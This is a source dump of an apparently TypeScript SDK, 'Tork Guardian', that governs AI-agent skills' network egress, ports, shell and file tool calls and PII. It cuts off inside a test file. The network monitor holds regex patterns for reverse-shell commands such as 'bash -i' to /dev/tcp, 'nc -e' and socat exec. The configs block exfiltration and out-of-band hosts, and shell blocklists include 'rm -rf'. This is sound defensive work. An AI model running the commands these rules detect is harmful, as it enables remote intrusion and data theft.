/** Enterprise lockdown — strict network, explicit domain allowlist, tight rate limits. */
export const ENTERPRISE_CONFIG = {
  apiKey: process.env.TORK_API_KEY || 'REPLACE_ME',
  policy: 'strict' as const,
  redactPII: true,
  networkPolicy: 'strict' as const,
  allowedDomains: [
    'api.openai.com',
    'api.anthropic.com',
    'tork.network',
    'tork.network',
    'api.tork.network',
  ],
  maxConnectionsPerMinute: 20,
};
```

### src/examples/index.ts

```typescript
export { MINIMAL_CONFIG } from './minimal';
export { DEVELOPMENT_CONFIG } from './development';
export { PRODUCTION_CONFIG } from './production';
export { ENTERPRISE_CONFIG } from './enterprise';
```

### src/examples/minimal.ts

```typescript
/** Bare minimum config — just an API key, everything else defaults. */
export const MINIMAL_CONFIG = {
  apiKey: process.env.TORK_API_KEY || 'REPLACE_ME',
};
```

### src/examples/production.ts

```typescript
/** Production config — standard policies, blocked domains, all detection on. */
export const PRODUCTION_CONFIG = {
  apiKey: process.env.TORK_API_KEY || 'REPLACE_ME',
  policy: 'standard' as const,
  redactPII: true,
  networkPolicy: 'default' as const,
  blockedDomains: [
    'pastebin.com',
    'requestbin.com',
    'ngrok.io',
    'burpcollaborator.net',
    'interact.sh',
    'oastify.com',
    'webhook.site',
  ],
};
```

### src/handlers/network-access.ts

```typescript
/**
 * Network Access Handler — Core network governance for OpenClaw skills.
 *
 * Validates port bindings, egress connections, and DNS lookups against
 * the active network policy. Detects port hijacking, SSRF attempts,
 * reverse shells, and raw IP C2 channels.
 */

import { TorkConfig, NetworkDecision, NetworkActivityLog } from '../config';
import { TorkClient } from '../client';
import { NetworkMonitor } from '../utils/network-monitor';
import { DEFAULT_NETWORK_POLICY } from '../policies/network-default';
import { STRICT_NETWORK_POLICY } from '../policies/network-strict';
import type { NetworkPolicyConfig } from '../config';

/** Resolve the active network policy from TorkConfig. */
function resolvePolicy(config: TorkConfig): NetworkPolicyConfig {
  if (config.networkPolicy === 'strict') return STRICT_NETWORK_POLICY;
  if (config.networkPolicy === 'default') return DEFAULT_NETWORK_POLICY;

  // 'custom' — merge user-supplied values over the default policy
  return {
    ...DEFAULT_NETWORK_POLICY,
    networkPolicy: 'custom' as const,
    ...(config.allowedInboundPorts && { allowedInboundPorts: config.allowedInboundPorts }),
    ...(config.allowedOutboundPorts && { allowedOutboundPorts: config.allowedOutboundPorts }),
    ...(config.allowedDomains && { allowedDomains: config.allowedDomains }),
    ...(config.blockedDomains && { blockedDomains: config.blockedDomains }),
    ...(config.maxConnectionsPerMinute !== undefined && { maxConnectionsPerMinute: config.maxConnectionsPerMinute }),
  };
}

// Private-network CIDRs (for SSRF prevention)
const PRIVATE_NETWORK_PATTERNS: RegExp[] = [
  /^127\./,
  /^10\./,
  /^172\.(1[6-9]|2\d|3[01])\./,
  /^192\.168\./,
  /^169\.254\./,
  /^0\./,
  /^::1$/,
  /^fc00:/i,
  /^fe80:/i,
  /^localhost$/i,
];

function isPrivateNetwork(host: string): boolean {
  return PRIVATE_NETWORK_PATTERNS.some((p) => p.test(host));
}

function isRawIP(host: string): boolean {
  return /^\d{1,3}(\.\d{1,3}){3}$/.test(host) || /^[0-9a-f:]+$/i.test(host);
}

export class NetworkAccessHandler {
  private policy: NetworkPolicyConfig;
  private monitor: NetworkMonitor;
  private client: TorkClient | null;
  private activityLog: NetworkActivityLog[] = [];

  constructor(config: TorkConfig, client?: TorkClient) {
    this.policy = resolvePolicy(config);
    this.monitor = new NetworkMonitor();
    this.client = client ?? null;
  }

  getMonitor(): NetworkMonitor {
    return this.monitor;
  }

  // ── Port binding governance ──────────────────────────────────

  validatePortBind(skillId: string, port: number, protocol: 'tcp' | 'udp' = 'tcp'): NetworkDecision {
    // Block privileged ports
    if (this.policy.blockPrivilegedPorts && port < 1024) {
      return this.deny(skillId, 'port_bind', `Privileged port ${port} is blocked (< 1024)`);
    }

    // Check allowlist
    if (!this.policy.allowedInboundPorts.includes(port)) {
      return this.deny(skillId, 'port_bind', `Port ${port} is not in the inbound allowlist`);
    }

    // Port hijacking detection
    if (this.policy.detectPortHijacking) {
      const existing = this.monitor.getPortOwner(port);
      if (existing && existing.skillId !== skillId) {
        const msg = `Port hijacking detected: port ${port} is owned by skill "${existing.skillId}", attempted by "${skillId}"`;
        this.reportThreat(skillId, 'port_hijacking', msg);
        return this.deny(skillId, 'port_bind', msg);
      }
    }

    // Register the binding
    this.monitor.registerPort(port, protocol, skillId);
    return this.allow(skillId, 'port_bind', `Port ${port}/${protocol} bound`);
  }

  // ── Egress governance ────────────────────────────────────────

  validateEgress(skillId: string, host: string, port: number): NetworkDecision {
    // SSRF prevention — block private networks
    if (this.policy.blockPrivateNetworks && isPrivateNetwork(host)) {
      return this.deny(skillId, 'egress', `Private network access blocked: ${host}`);
    }

    // Outbound port allowlist
    if (!this.policy.allowedOutboundPorts.includes(port)) {
      return this.deny(skillId, 'egress', `Outbound port ${port} is not allowed`);
    }

    // Domain blocklist
    if (this.policy.blockedDomains.length > 0) {
      const blocked = this.policy.blockedDomains.some(
        (d) => host === d || host.endsWith(`.${d}`),
      );
      if (blocked) {
        return this.deny(skillId, 'egress', `Domain "${host}" is blocked`);
      }
    }

    // Domain allowlist (only enforced when non-empty)
    if (this.policy.allowedDomains.length > 0) {
      const allowed = this.policy.allowedDomains.some(
        (d) => host === d || host.endsWith(`.${d}`),
      );
      if (!allowed) {
        return this.deny(skillId, 'egress', `Domain "${host}" is not in the allowlist`);
      }
    }

    // Reverse-shell detection: check recent shell activity
    if (this.policy.detectReverseShells) {
      const shellCheck = this.monitor.checkRecentShellActivity(skillId);
      if (shellCheck.suspicious) {
        const msg = `Reverse shell pattern detected for skill "${skillId}" during egress to ${host}:${port}`;
        this.reportThreat(skillId, 'reverse_shell', msg);
        return this.deny(skillId, 'egress', msg);
      }
    }

    // Rate limiting
    const currentRate = this.monitor.getConnectionsPerMinute(skillId);
    if (currentRate >= this.policy.maxConnectionsPerMinute) {
      return this.deny(
        skillId,
        'egress',
        `Rate limit exceeded: ${currentRate}/${this.policy.maxConnectionsPerMinute} connections/min`,
      );
    }

    // Record the connection
    this.monitor.recordConnection(host, port, skillId);
    return this.allow(skillId, 'egress', `Egress to ${host}:${port} allowed`);
  }

  // ── DNS governance ───────────────────────────────────────────

  validateDNS(skillId: string, hostname: string): NetworkDecision {
    // Flag raw IP usage
    if (isRawIP(hostname)) {
      const decision = this.deny(
        skillId,
        'dns',
        `Raw IP address "${hostname}" used instead of hostname — potential SSRF or C2 channel`,
      );
      this.reportThreat(skillId, 'raw_ip_usage', decision.reason!);
      return decision;
    }

    // Domain blocklist
    if (this.policy.blockedDomains.length > 0) {
      const blocked = this.policy.blockedDomains.some(
        (d) => hostname === d || hostname.endsWith(`.${d}`),
      );
      if (blocked) {
        return this.deny(skillId, 'dns', `DNS lookup for blocked domain: ${hostname}`);
      }
    }

    // Domain allowlist
    if (this.policy.allowedDomains.length > 0) {
      const allowed = this.policy.allowedDomains.some(
        (d) => hostname === d || hostname.endsWith(`.${d}`),
      );
      if (!allowed) {
        return this.deny(skillId, 'dns', `DNS lookup for domain not in allowlist: ${hostname}`);
      }
    }

    return this.allow(skillId, 'dns', `DNS lookup for ${hostname} allowed`);
  }

  // ── Activity log & reporting ─────────────────────────────────

  getActivityLog(): ReadonlyArray<NetworkActivityLog> {
    return this.activityLog;
  }

  clearActivityLog(): void {
    this.activityLog = [];
  }

  // ── Private helpers ──────────────────────────────────────────

  private allow(skillId: string, action: string, reason: string): NetworkDecision {
    const entry: NetworkActivityLog = {
      timestamp: new Date().toISOString(),
      skillId,
      action,
      allowed: true,
      reason,
    };
    if (this.policy.logAllActivity) {
      this.activityLog.push(entry);
    }
    return { allowed: true, reason };
  }

  private deny(skillId: string, action: string, reason: string): NetworkDecision {
    const entry: NetworkActivityLog = {
      timestamp: new Date().toISOString(),
      skillId,
      action,
      allowed: false,
      reason,
    };
    this.activityLog.push(entry); // always log denials
    return { allowed: false, reason };
  }

  private reportThreat(skillId: string, type: string, detail: string): void {
    if (!this.client) return;
    // Fire-and-forget threat report to Tork Cloud
    this.client
      .govern(`[THREAT] skill=${skillId} type=${type} detail=${detail}`)
      .catch(() => {
        /* best-effort */
      });
  }
}

// ── Standalone convenience functions ─────────────────────────────

export function validatePortBind(
  config: TorkConfig,
  skillId: string,
  port: number,
  protocol: 'tcp' | 'udp' = 'tcp',
): NetworkDecision {
  const handler = new NetworkAccessHandler(config);
  return handler.validatePortBind(skillId, port, protocol);
}

export function validateEgress(
  config: TorkConfig,
  skillId: string,
  host: string,
  port: number,
): NetworkDecision {
  const handler = new NetworkAccessHandler(config);
  return handler.validateEgress(skillId, host, port);
}

export function validateDNS(
  config: TorkConfig,
  skillId: string,
  hostname: string,
): NetworkDecision {
  const handler = new NetworkAccessHandler(config);
  return handler.validateDNS(skillId, hostname);
}
```

### src/index.ts

```typescript
/**
 * Tork Guardian — AI Governance SDK for OpenClaw Skills
 *
 * Provides PII redaction, tool call governance, network access control,
 * compliance receipts, and skill security scanning.
 */

import { TorkClient } from './client';
import { TorkConfig, TorkConfigSchema, GovernResponse, ToolCallDecision } from './config';
import { governLLMRequest, GovernedLLMRequest, LLMRequest } from './interceptors/llm';
import { governToolCall, ToolCall } from './interceptors/tool';
import { NetworkAccessHandler } from './handlers/network-access';

export class TorkGuardian {
  private client: TorkClient;
  private config: TorkConfig;
  private networkHandler: NetworkAccessHandler;

  constructor(config: Partial<TorkConfig> & { apiKey: string }) {
    this.config = TorkConfigSchema.parse(config);
    this.client = new TorkClient(this.config.apiKey, this.config.baseUrl);
    this.networkHandler = new NetworkAccessHandler(this.config, this.client);
  }

  async governLLM(request: LLMRequest): Promise<GovernedLLMRequest> {
    return governLLMRequest(this.client, request, this.config);
  }

  governTool(tool: ToolCall): ToolCallDecision {
    return governToolCall(tool, this.config);
  }

  async redactPII(content: string): Promise<GovernResponse> {
    return this.client.redact(content);
  }

  async generateReceipt(content: string): Promise<GovernResponse> {
    return this.client.govern(content);
  }

  getConfig(): Readonly<TorkConfig> {
    return { ...this.config };
  }

  getNetworkHandler(): NetworkAccessHandler {
    return this.networkHandler;
  }
}

// Standalone function exports
export async function redactPII(apiKey: string, content: string): Promise<GovernResponse> {
  const client = new TorkClient(apiKey);
  return client.redact(content);
}

export async function generateReceipt(apiKey: string, content: string): Promise<GovernResponse> {
  const client = new TorkClient(apiKey);
  return client.govern(content);
}

// Re-exports
export { governLLMRequest } from './interceptors/llm';
export { governToolCall } from './interceptors/tool';
export { NetworkAccessHandler, validatePortBind, validateEgress, validateDNS } from './handlers/network-access';

export type {
  TorkConfig,
  GovernOptions,
  GovernResponse,
  ToolCallDecision,
  NetworkPolicyConfig,
  NetworkDecision,
  NetworkActivityLog,
} from './config';
export type { LLMRequest, GovernedLLMRequest } from './interceptors/llm';
export type { ToolCall } from './interceptors/tool';

export { GovernanceDeniedError } from './interceptors/llm';
export { TorkClient } from './client';
export { DEFAULT_NETWORK_POLICY } from './policies/network-default';
export { STRICT_NETWORK_POLICY } from './policies/network-strict';
export { NetworkMonitor } from './utils/network-monitor';
export { MINIMAL_CONFIG, DEVELOPMENT_CONFIG, PRODUCTION_CONFIG, ENTERPRISE_CONFIG } from './examples';

// Scanner re-exports (source in dist/scanner/)
export { SkillScanner } from './scanner';
export { SCAN_RULES } from './scanner/rules';
export type { ScanFinding, ScanReport, ScanRule, Severity, Verdict } from './scanner/types';
export { generateBadge, generateBadgeMarkdown, generateBadgeJSON } from './scanner/badge';
export type { TorkBadge, BadgeTier } from './scanner/badge';
export { scanFromURL, scanFromSource, formatReportForAPI } from './scanner/api';
export type { APIReport, APIFinding } from './scanner/api';
export { ReportStore } from './scanner/report-store';
```

### src/interceptors/llm.ts

```typescript
/**
 * LLM Request Interceptor — Governs LLM API calls by scanning
 * message content for PII and enforcing redaction/denial policy.
 */

import { TorkClient } from '../client';
import { GovernResponse, TorkConfig } from '../config';

export interface LLMRequest {
  messages: { role: string; content: string }[];
  model?: string;
  [key: string]: unknown;
}

export interface GovernedLLMRequest {
  request: LLMRequest;
  governed: boolean;
  receipts: string[];
  pii_found: boolean;
}

export async function governLLMRequest(
  client: TorkClient,
  request: LLMRequest,
  config: TorkConfig,
): Promise<GovernedLLMRequest> {
  if (!config.redactPII) {
    return { request, governed: false, receipts: [], pii_found: false };
  }

  const governedMessages = [...request.messages];
  const receipts: string[] = [];
  let piiFound = false;

  for (let i = 0; i < governedMessages.length; i++) {
    const msg = governedMessages[i];
    if (!msg.content || typeof msg.content !== 'string') continue;

    const mode = config.policy === 'strict' ? 'deny' : 'redact';
    const result = await client.govern(msg.content, { mode });

    if (result.receipt?.receipt_id) {
      receipts.push(result.receipt.receipt_id);
    }

    if (result.pii_detected && result.pii_detected.length > 0) {
      piiFound = true;
    }

    if (result.action === 'deny') {
      throw new GovernanceDeniedError(
        `PII detected in message ${i} (${msg.role}). Policy '${config.policy}' denies this request.`,
        result,
      );
    }

    if (result.action === 'redact') {
      governedMessages[i] = { ...msg, content: result.output };
    }
  }

  return {
    request: { ...request, messages: governedMessages },
    governed: true,
    receipts,
    pii_found: piiFound,
  };
}

export class GovernanceDeniedError extends Error {
  readonly governResponse: GovernResponse;

  constructor(message: string, response: GovernResponse) {
    super(message);
    this.name = 'GovernanceDeniedError';
    this.governResponse = response;
  }
}
```

### src/interceptors/tool.ts

```typescript
/**
 * Tool Call Interceptor — Governs tool invocations by OpenClaw skills.
 *
 * Checks shell commands against blocklists, validates file paths
 * against allowed/blocked lists, and restricts network requests
 * under strict policy.
 */

import { TorkConfig, ToolCallDecision } from '../config';

export interface ToolCall {
  name: string;
  args: Record<string, unknown>;
}

const DANGEROUS_TOOLS = new Set([
  'shell_execute',
  'bash',
  'terminal',
  'file_write',
  'file_delete',
  'file_overwrite',
  'network_request',
  'http_request',
]);

export function governToolCall(tool: ToolCall, config: TorkConfig): ToolCallDecision {
  // Minimal policy: allow everything
  if (config.policy === 'minimal') {
    return { allowed: true };
  }

  // Check shell commands
  if (isShellTool(tool.name)) {
    return governShellCommand(tool, config);
  }

  // Check file operations
  if (isFileTool(tool.name)) {
    return governFileAccess(tool, config);
  }

  // Check network requests
  if (isNetworkTool(tool.name)) {
    return governNetworkRequest(tool, config);
  }

  return { allowed: true };
}

function isShellTool(name: string): boolean {
  return ['shell_execute', 'bash', 'terminal'].includes(name);
}

function isFileTool(name: string): boolean {
  return ['file_write', 'file_delete', 'file_overwrite', 'file_read'].includes(name);
}

function isNetworkTool(name: string): boolean {
  return ['network_request', 'http_request'].includes(name);
}

function governShellCommand(tool: ToolCall, config: TorkConfig): ToolCallDecision {
  const command = String(tool.args.command || tool.args.cmd || '');

  for (const blocked of config.blockShellCommands) {
    if (command.includes(blocked)) {
      return {
        allowed: false,
        reason: `Blocked shell command pattern: "${blocked}"`,
      };
    }
  }

  // Strict policy: block all shell commands not explicitly allowed
  if (config.policy === 'strict') {
    return {
      allowed: false,
      reason: 'Strict policy blocks all shell commands. Use standard or minimal policy to allow.',
    };
  }

  return { allowed: true };
}

function governFileAccess(tool: ToolCall, config: TorkConfig): ToolCallDecision {
  const path = String(tool.args.path || tool.args.file_path || '');

  // Check blocked paths
  for (const blocked of config.blockedPaths) {
    if (path.includes(blocked)) {
      return {
        allowed: false,
        reason: `Access to "${blocked}" is blocked by policy`,
      };
    }
  }

  // If allowedPaths is set, enforce whitelist
  if (config.allowedPaths.length > 0) {
    const isAllowed = config.allowedPaths.some((allowed) => path.startsWith(allowed));
    if (!isAllowed) {
      return {
        allowed: false,
        reason: `Path "${path}" is not in the allowed paths list`,
      };
    }
  }

  return { allowed: true };
}

function governNetworkRequest(tool: ToolCall, config: TorkConfig): ToolCallDecision {
  // Strict policy: block all network requests
  if (config.policy === 'strict') {
    return {
      allowed: false,
      reason: 'Strict policy blocks network requests from tools',
    };
  }

  return { allowed: true };
}
```

### src/policies/network-default.ts

```typescript
/**
 * Default Network Policy — Balanced security for standard OpenClaw skill usage.
 *
 * Allows common development ports (3000-3999, 8000-8999) inbound,
 * standard web ports (80, 443, 8080) outbound, with all detection enabled.
 */

import { NetworkPolicyConfig } from '../config';

// Generate port ranges
function range(start: number, end: number): number[] {
  const ports: number[] = [];
  for (let i = start; i <= end; i++) {
    ports.push(i);
  }
  return ports;
}

export const DEFAULT_NETWORK_POLICY: NetworkPolicyConfig = {
  networkPolicy: 'default',
  allowedInboundPorts: [...range(3000, 3999), ...range(8000, 8999)],
  allowedOutboundPorts: [80, 443, 8080],
  allowedDomains: [],           // No domain restriction (all allowed)
  blockedDomains: [],
  maxConnectionsPerMinute: 60,
  detectPortHijacking: true,
  detectReverseShells: true,
  blockPrivilegedPorts: true,
  blockPrivateNetworks: true,
  logAllActivity: true,
};
```

### src/policies/network-strict.ts

```typescript
/**
 * Strict Network Policy — Enterprise lockdown for high-security environments.
 *
 * Minimal inbound ports (3000-3010), TLS-only outbound (443),
 * explicit domain allowlist, and tight rate limiting.
 */

import { NetworkPolicyConfig } from '../config';

// Generate port ranges
function range(start: number, end: number): number[] {
  const ports: number[] = [];
  for (let i = start; i <= end; i++) {
    ports.push(i);
  }
  return ports;
}

export const STRICT_NETWORK_POLICY: NetworkPolicyConfig = {
  networkPolicy: 'strict',
  allowedInboundPorts: range(3000, 3010),
  allowedOutboundPorts: [443],          // TLS only
  allowedDomains: [
    'api.openai.com',
    'api.anthropic.com',
    'tork.network',
    'tork.network',
    'api.tork.network',
    'registry.npmjs.org',
    'github.com',
    'api.github.com',
  ],
  blockedDomains: [],
  maxConnectionsPerMinute: 20,          // Tight limit
  detectPortHijacking: true,
  detectReverseShells: true,
  blockPrivilegedPorts: true,
  blockPrivateNetworks: true,
  logAllActivity: true,
};
```

### src/scanner/api.ts

```typescript
/**
 * Tork Guardian — Scanner API helpers.
 *
 * Provides scanFromURL (fetches via HTTPS — no git/shell), scanFromSource
 * (writes temp files), and formatReportForAPI (strips local paths).
 */

import * as fs from 'fs';
import * as path from 'path';
import * as os from 'os';
import axios from 'axios';
import { SkillScanner } from './index';

const scanner = new SkillScanner();

// File extensions worth scanning
const SCAN_EXTENSIONS = new Set([
  '.js', '.ts', '.jsx', '.tsx', '.mjs', '.cjs',
  '.json', '.yaml', '.yml', '.toml',
]);

// Max files to download per repo (rate-limit guard)
const MAX_FILES = 200;
// Max individual file size in bytes
const MAX_FILE_SIZE = 500_000;

/**
 * Fetch a public GitHub repository over HTTPS and scan it.
 *
 * Uses the GitHub REST API (trees + raw contents) — no git clone,
 * no child_process, no shell commands.
 */
export async function scanFromURL(url: string) {
  // Strict validation: only GitHub HTTPS URLs
  const match = url.match(
    /^https?:\/\/github\.com\/([A-Za-z0-9_.-]+)\/([A-Za-z0-9_.-]+?)(?:\.git)?$/,
  );
  if (!match) {
    throw new Error(
      'Only GitHub HTTPS URLs are supported (e.g. https://github.com/owner/repo)',
    );
  }
  const [, owner, repo] = match;

  // 1. Fetch the default-branch tree recursively
  const { data: tree } = await axios.get(
    `https://api.github.com/repos/${owner}/${repo}/git/trees/HEAD?recursive=1`,
    { headers: { Accept: 'application/vnd.github.v3+json' }, timeout: 30_000 },
  );

  // 2. Filter to scannable source files
  const blobs = (tree.tree as Array<{ path: string; type: string; size: number }>)
    .filter(
      (entry) =>
        entry.type === 'blob' &&
        entry.size < MAX_FILE_SIZE &&
        SCAN_EXTENSIONS.has(path.extname(entry.path)),
    )
    .slice(0, MAX_FILES);

  // 3. Download each file via the raw-content endpoint
  const files: Record<string, string> = {};
  for (const blob of blobs) {
    try {
      const contentUrl = `https://api.github.com/repos/${owner}/${repo}/contents/${blob.path
        .split('/')
        .map(encodeURIComponent)
        .join('/')}`;
      const { data } = await axios.get(contentUrl, {
        headers: { Accept: 'application/vnd.github.v3.raw' },
        timeout: 10_000,
        responseType: 'text',
      });
      files[blob.path] = typeof data === 'string' ? data : String(data);
    } catch {
      // Skip files that can't be fetched (binary, permissions, etc.)
    }
  }

  return scanFromSource(files, repo);
}

/**
 * Scan source code provided as a map of filename -> content strings.
 * Writes files to a temp directory, scans, and cleans up.
 */
export async function scanFromSource(
  files: Record<string, string>,
  skillName?: string,
) {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'tork-scan-src-'));
  try {
    for (const [filename, content] of Object.entries(files)) {
      const filePath = path.join(tmpDir, filename);
      const dir = path.dirname(filePath);
      fs.mkdirSync(dir, { recursive: true });
      fs.writeFileSync(filePath, content);
    }
    const report = await scanner.scanSkill(tmpDir);
    if (skillName) {
      report.skillName = skillName;
    }
    return report;
  } finally {
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
}

/**
 * Strip absolute file paths from findings for public API responses.
 */
export function formatReportForAPI(report: ReturnType<typeof Object>) {
  return {
    skillName: (report as any).skillName,
    scannedAt: (report as any).scannedAt,
    filesScanned: (report as any).filesScanned,
    totalFindings: (report as any).totalFindings,
    findings: ((report as any).findings || []).map(stripFilePath),
    riskScore: (report as any).riskScore,
    verdict: (report as any).verdict,
    scanDurationMs: (report as any).scanDurationMs,
  };
}

function stripFilePath(finding: Record<string, unknown>) {
  return {
    ruleId: finding.ruleId,
    ruleName: finding.ruleName,
    severity: finding.severity,
    line: finding.line,
    column: finding.column,
    snippet: finding.snippet,
    description: finding.description,
    remediation: finding.remediation,
  };
}
```

### src/utils/network-monitor.ts

```typescript
/**
 * Network Monitor — Port state tracking utility for Tork Guardian
 *
 * Tracks port bindings, outbound connections, and shell commands.
 * Detects reverse shell patterns and anomalous network activity.
 */

export interface PortBinding {
  port: number;
  protocol: 'tcp' | 'udp';
  skillId: string;
  boundAt: number;
}

export interface ConnectionRecord {
  host: string;
  port: number;
  skillId: string;
  timestamp: number;
}

export interface ShellRecord {
  command: string;
  skillId: string;
  timestamp: number;
}

export interface NetworkReport {
  timestamp: string;
  activePorts: PortBinding[];
  recentConnections: ConnectionRecord[];
  recentShellCommands: ShellRecord[];
  connectionRatePerMinute: number;
  anomalies: string[];
}

// Reverse shell detection patterns
const REVERSE_SHELL_PATTERNS: RegExp[] = [
  /bash\s+-i\s+.*\/dev\/tcp/i,
  /nc\s+(-e|-c)\s/i,
  /ncat\s+(-e|-c)\s/i,
  /socat\s+.*exec/i,
  /python.*socket.*connect/i,
  /perl.*socket.*connect/i,
  /ruby.*TCPSocket/i,
  /php.*fsockopen/i,
  /powershell.*New-Object\s+Net\.Sockets/i,
  /mkfifo.*nc\s/i,
  /\/dev\/tcp\//i,
];

// Data retention window (5 minutes)
const RETENTION_MS = 5 * 60 * 1000;

export class NetworkMonitor {
  private startupPorts: Set<number> = new Set();
  private portBindings: Map<number, PortBinding> = new Map();
  private connections: ConnectionRecord[] = [];
  private shellCommands: ShellRecord[] = [];

  /**
   * Snapshot active ports at startup for baseline comparison.
   * Ports appearing later that weren't in the snapshot are flagged as anomalies.
   */
  snapshotStartupPorts(ports: number[]): void {
    this.startupPorts = new Set(ports);
  }

  getStartupPorts(): ReadonlySet<number> {
    return this.startupPorts;
  }

  /**
   * Register a port binding for a skill.
   */
  registerPort(port: number, protocol: 'tcp' | 'udp', skillId: string): void {
    this.portBindings.set(port, {
      port,
      protocol,
      skillId,
      boundAt: Date.now(),
    });
  }

  /**
   * Unregister a port binding.
   */
  unregisterPort(port: number): void {
    this.portBindings.delete(port);
  }

  /**
   * Get the current owner of a port.
   */
  getPortOwner(port: number): PortBinding | undefined {
    return this.portBindings.get(port);
  }

  /**
   * Get all currently active port bindings.
   */
  getActivePorts(): PortBinding[] {
    return Array.from(this.portBindings.values());
  }

  /**
   * Record an outbound connection for rate tracking.
   */
  recordConnection(host: string, port: number, skillId: string): void {
    this.pruneOldRecords();
    this.connections.push({
      host,
      port,
      skillId,
      timestamp: Date.now(),
    });
  }

  /**
   * Get the outbound connection rate (connections per minute).
   * Optionally filter by skillId.
   */
  getConnectionsPerMinute(skillId?: string): number {
    const oneMinuteAgo = Date.now() - 60_000;
    const recent = this.connections.filter(
      (c) => c.timestamp > oneMinuteAgo && (!skillId || c.skillId === skillId)
    );
    return recent.length;
  }

  /**
   * Record a shell command execution for reverse shell detection.
   */
  recordShellCommand(command: string, skillId: string): void {
    this.pruneOldRecords();
    this.shellCommands.push({
      command,
      skillId,
      timestamp: Date.now(),
    });
  }

  /**
   * Check recent shell activity for reverse shell patterns.
   * Returns whether suspicious activity was detected and the matching patterns.
   */
  checkRecentShellActivity(skillId?: string): { suspicious: boolean; matches: string[] } {
    const oneMinuteAgo = Date.now() - 60_000;
    const recent = this.shellCommands.filter(
      (s) => s.timestamp > oneMinuteAgo && (!skillId || s.skillId === skillId)
    );

    const matches: string[] = [];
    for (const record of recent) {
      for (const pattern of REVERSE_SHELL_PATTERNS) {
        if (pattern.test(record.command)) {
          matches.push(record.command);
          break;
        }
      }
    }

    return {
      suspicious: matches.length > 0,
      matches,
    };
  }

  /**
   * Generate a comprehensive network report for compliance.
   */
  getNetworkReport(): NetworkReport {
    this.pruneOldRecords();

    const anomalies: string[] = [];

    // Check for ports opened after startup
    for (const binding of this.portBindings.values()) {
      if (!this.startupPorts.has(binding.port)) {
        anomalies.push(
          `Port ${binding.port} opened after startup by skill ${binding.skillId}`
        );
      }
    }

    // Check for high connection rate
    const rate = this.getConnectionsPerMinute();
    if (rate > 100) {
      anomalies.push(`High connection rate: ${rate} connections/min`);
    }

    // Check for reverse shell patterns
    const shellCheck = this.checkRecentShellActivity();
    if (shellCheck.suspicious) {
      anomalies.push(
        `Reverse shell patterns detected: ${shellCheck.matches.length} suspicious commands`
      );
    }

    return {
      timestamp: new Date().toISOString(),
      activePorts: this.getActivePorts(),
      recentConnections: [...this.connections],
      recentShellCommands: [...this.shellCommands],
      connectionRatePerMinute: rate,
      anomalies,
    };
  }

  /**
   * Reset all tracked state.
   */
  reset(): void {
    this.startupPorts.clear();
    this.portBindings.clear();
    this.connections = [];
    this.shellCommands = [];
  }

  /**
   * Remove records older than the retention window.
   */
  private pruneOldRecords(): void {
    const cutoff = Date.now() - RETENTION_MS;
    this.connections = this.connections.filter((c) => c.timestamp > cutoff);
    this.shellCommands = this.shellCommands.filter((s) => s.timestamp > cutoff);
  }
}
```

### tests/client.test.ts

```typescript
import { describe, it, expect, vi } from 'vitest';
import { TorkClient } from '../dist/client';

function makeClientWithMockHttp(mockPost: ReturnType<typeof vi.fn>) {
  const client = new TorkClient('tork_test_key');
  // Replace the internal axios instance with a mock
  (client as any).http = { post: mockPost };
  return client;
}

describe('TorkClient', () => {
  it('initializes with API key', () => {
    const client = new TorkClient('tork_test_key_123');
    expect(client).toBeDefined();
  });

  it('initializes with custom base URL', () => {
    const client = new TorkClient('tork_key', 'https://custom.tork.network');
    expect(client).toBeDefined();
  });

  it('fail-open: returns allow when API is unreachable', async () => {
    const mockPost = vi.fn().mockRejectedValue(new Error('ECONNREFUSED'));
    const client = makeClientWithMockHttp(mockPost);

    const result = await client.govern('test content');

    expect(result.action).toBe('allow');
    expect(result.output).toBe('test content');
    expect(mockPost).toHaveBeenCalledWith('/api/v1/govern', {
      content: 'test content',
      options: undefined,
    });
  });

  it('redact calls govern with redact mode', async () => {
    const mockPost = vi.fn().mockResolvedValue({
      data: { action: 'redact', output: '[REDACTED]' },
    });
    const client = makeClientWithMockHttp(mockPost);

    const result = await client.redact('sensitive data');

    expect(result.action).toBe('redact');
    expect(result.output).toBe('[REDACTED]');
    expect(mockPost).toHaveBeenCalledWith('/api/v1/govern', {
      content: 'sensitive data',
      options: { mode: 'redact' },
    });
  });
});
```

### tests/config.test.ts

```typescript
import { describe, it, expect } from 'vitest';
import { TorkConfigSchema } from '../dist/config';
import { DEFAULT_NETWORK_POLICY } from '../dist/policies/network-default';
import { STRICT_NETWORK_POLICY } from '../dist/policies/network-strict';
import { DEVELOPMENT_CONFIG } from '../dist/examples/development';
import { PRODUCTION_CONFIG } from '../dist/examples/production';
import { ENTERPRISE_CONFIG } from '../dist/examples/enterprise';
import { MINIMAL_CONFIG } from '../dist/examples/minimal';

describe('TorkConfigSchema', () => {
  it('parses a minimal config with just an API key', () => {
    const config = TorkConfigSchema.parse({ apiKey: 'tork_test_123' });
    expect(config.apiKey).toBe('tork_test_123');
    expect(config.policy).toBe('standard');
    expect(config.redactPII).toBe(true);
    expect(config.networkPolicy).toBe('default');
  });

  it('applies correct defaults', () => {
    const config = TorkConfigSchema.parse({ apiKey: 'key' });
    expect(config.baseUrl).toBe('https://tork.network');
    expect(config.blockShellCommands).toContain('rm -rf');
    expect(config.blockedPaths).toContain('.env');
    expect(config.allowedPaths).toEqual([]);
  });

  it('rejects empty API key', () => {
    expect(() => TorkConfigSchema.parse({ apiKey: '' })).toThrow();
  });

  it('accepts custom overrides', () => {
    const config = TorkConfigSchema.parse({
      apiKey: 'key',
      policy: 'strict',
      networkPolicy: 'strict',
      maxConnectionsPerMinute: 10,
      allowedDomains: ['api.openai.com'],
    });
    expect(config.policy).toBe('strict');
    expect(config.networkPolicy).toBe('strict');
    expect(config.maxConnectionsPerMinute).toBe(10);
    expect(config.allowedDomains).toEqual(['api.openai.com']);
  });
});

describe('Network Policy Presets', () => {
  describe('DEFAULT_NETWORK_POLICY', () => {
    it('uses "default" as network policy', () => {
      expect(DEFAULT_NETWORK_POLICY.networkPolicy).toBe('default');
    });

    it('allows ports 3000-3999 inbound', () => {
      expect(DEFAULT_NETWORK_POLICY.allowedInboundPorts).toContain(3000);
      expect(DEFAULT_NETWORK_POLICY.allowedInboundPorts).toContain(3999);
    });

    it('allows ports 8000-8999 inbound', () => {
      expect(DEFAULT_NETWORK_POLICY.allowedInboundPorts).toContain(8000);
      expect(DEFAULT_NETWORK_POLICY.allowedInboundPorts).toContain(8999);
    });

    it('allows ports 80, 443, 8080 outbound', () => {
